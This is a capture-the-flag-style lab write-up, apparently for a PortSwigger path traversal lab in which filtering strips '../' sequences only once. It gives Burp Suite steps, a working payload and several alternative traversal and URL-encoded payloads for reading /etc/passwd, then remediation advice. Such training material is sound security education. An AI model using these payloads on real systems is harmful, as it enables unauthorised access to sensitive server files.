# Lab: File path traversal, traversal sequences stripped non-recursively

**Difficulty:** Practitioner  
**Status:** Solved  
**Category:** Path Traversal

### Objective
Bypass non-recursive path traversal sequence filtering and retrieve the contents of `/etc/passwd`.

### Vulnerability
The application removes path traversal sequences (`../`) from user-supplied filenames before processing them. However, this filtering is performed only once and does not recursively check the modified input.

### Exploitation

1. Open the lab and browse the product page.
2. Intercept a product image request using Burp Suite.
3. Send the request to Repeater.
4. Locate the `filename` parameter.
5. Replace its value with:

**Payload:**
```text
....//....//....//etc/passwd
```

6. Send the request.
7. Observe the response containing the contents of `/etc/passwd`.

### Alternative Payloads

**1. Repeated traversal sequences**
```text
....//....//....//etc/passwd
....//....//....//....//etc/passwd
```

**2. Mixed traversal patterns**
```text
....//../....//../etc/passwd
....\/....\/....\/etc/passwd
```

**3. URL-encoded variation**
```text
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
```

*Note: These are alternative testing variations, not confirmed working payloads for this lab. The primary payload above is the confirmed solution.*

### Key Finding
The application used non-recursive filtering to remove `../` sequences. By using `....//`, the remaining characters formed valid traversal sequences after the filtering process.

### Remediation
- Use canonicalization before validating file paths.
- Validate the normalized path against an authorized base directory.
- Reject paths that resolve outside the permitted directory.
- Avoid relying on simple string replacement for security filtering.
- Use an allowlist of permitted filenames.

### References
- [PortSwigger - Path Traversal](https://portswigger.net/web-security/file-path-traversal)
- [PortSwigger - Lab: Non-recursive Sequence Stripping](https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively)
